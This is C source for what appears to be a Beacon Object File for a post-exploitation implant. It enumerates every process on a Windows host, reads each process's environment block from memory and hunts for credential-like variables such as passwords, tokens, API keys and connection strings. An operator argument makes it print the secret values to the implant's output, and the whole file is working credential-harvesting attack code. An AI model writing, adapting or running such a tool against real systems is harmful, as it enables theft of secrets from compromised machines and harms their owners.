/*
 * bof-envvarhunt [keywords] [reveal]
 *
 * Walk every process PEB (NtQueryInformationProcess + ReadProcessMemory) and
 * look for credential-ish environment variables.  Default keywords:
 *   pass,pwd,secret,token,key,cred,api,auth,conn,user,sql,proxy
 *
 * Values are redacted by default: printing them would put secrets in the
 * operator log.  Pass reveal=1 to print the value (explicit operator choice).
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "prochunt.h"

static const char *g_keys;
static int g_reveal;
static int g_hits;
static int g_procs;

static int key_match(const char *s)
{
    const char *k = g_keys;
    while (k && *k) {
        char one[64];
        int n = 0;
        while (*k == ' ' || *k == ',') k++;
        if (!*k) break;
        while (*k && *k != ',' && *k != ' ' && n < 63) one[n++] = *k++;
        one[n] = 0;
        if (!one[0]) continue;
        {
            int i;
            for (i = 0; s[i]; i++) {
                int j;
                for (j = 0; one[j]; j++) {
                    char a = s[i + j], b = one[j];
                    if (!a) break;
                    if (a >= 'A' && a <= 'Z') a += 32;
                    if (b >= 'A' && b <= 'Z') b += 32;
                    if (a != b) break;
                }
                if (!one[j]) return 1;
            }
        }
    }
    return 0;
}

static int proc_cb(const bof_proc_entry *pe, void *ctx)
{
    HANDLE hp;
    unsigned long long peb = 0, params = 0;
    wchar_t *env = NULL;
    int bytes;

    (void)ctx;
    if (pe->pid == 0 || pe->pid == 4) return 0;

    hp = KERNEL32$OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_READ,
                              FALSE, pe->pid);
    if (!hp) return 0;
    g_procs++;

    if (bof_proc_peb(hp, &peb, &params) != 0 || !params) {
        KERNEL32$CloseHandle(hp);
        return 0;
    }
    bytes = bof_proc_envw(hp, params, &env);
    if (bytes <= 0 || !env) {
        KERNEL32$CloseHandle(hp);
        return 0;
    }

    {
        wchar_t *p = env;
        int guard = 0;
        while (*p && guard++ < 4096) {
            int wlen = bof_wcslen(p);
            char line[2048];
            bof_w2a(p, line, sizeof(line));
            if (key_match(line)) {
                char *eq = bof_strchr(line, '=');
                if (eq) {
                    *eq = 0;
                    BeaconPrintf(CALLBACK_OUTPUT, "PID %-6lu %-32s %s\n",
                                 (unsigned long)pe->pid,
                                 pe->image[0] ? pe->image : "?", line);
                    if (g_reveal) {
                        BeaconPrintf(CALLBACK_OUTPUT, "        = %s\n", eq + 1);
                    } else {
                        BeaconPrintf(CALLBACK_OUTPUT,
                                     "        = <redacted, %d chars>\n",
                                     bof_strlen(eq + 1));
                    }
                }
                g_hits++;
            }
            p += wlen + 1;
        }
    }

    KERNEL32$VirtualFree(env, 0, MEM_RELEASE);
    KERNEL32$CloseHandle(hp);
    return 0;
}

void go(char *args, int alen)
{
    datap parser;
    char *keys = "";
    int klen = 0;

    BeaconDataParse(&parser, args, alen);
    keys = BeaconDataExtract(&parser, &klen);
    g_reveal = BeaconDataInt(&parser);
    if (!keys || !keys[0])
        keys = "pass,pwd,secret,token,key,cred,api,auth,conn,user,sql,proxy";
    g_keys = keys;
    g_hits = 0;
    g_procs = 0;

    BeaconPrintf(CALLBACK_OUTPUT, "================ Environment hunt ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] keywords: %s (values %s)\n", keys,
                 g_reveal ? "shown" : "redacted");
    if (bof_enum_processes(proc_cb, NULL) != 0) {
        bof_error_ntstatus("NtQuerySystemInformation(SystemProcessInformation)",
                           (NTSTATUS)0xC0000004L,
                           "process enumeration failed; try again");
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "\n[*] %d process(es) readable, %d matching variable(s)\n",
                 g_procs, g_hits);
    if (!g_reveal && g_hits)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] rerun with the second argument set to 1 to show values\n");
}
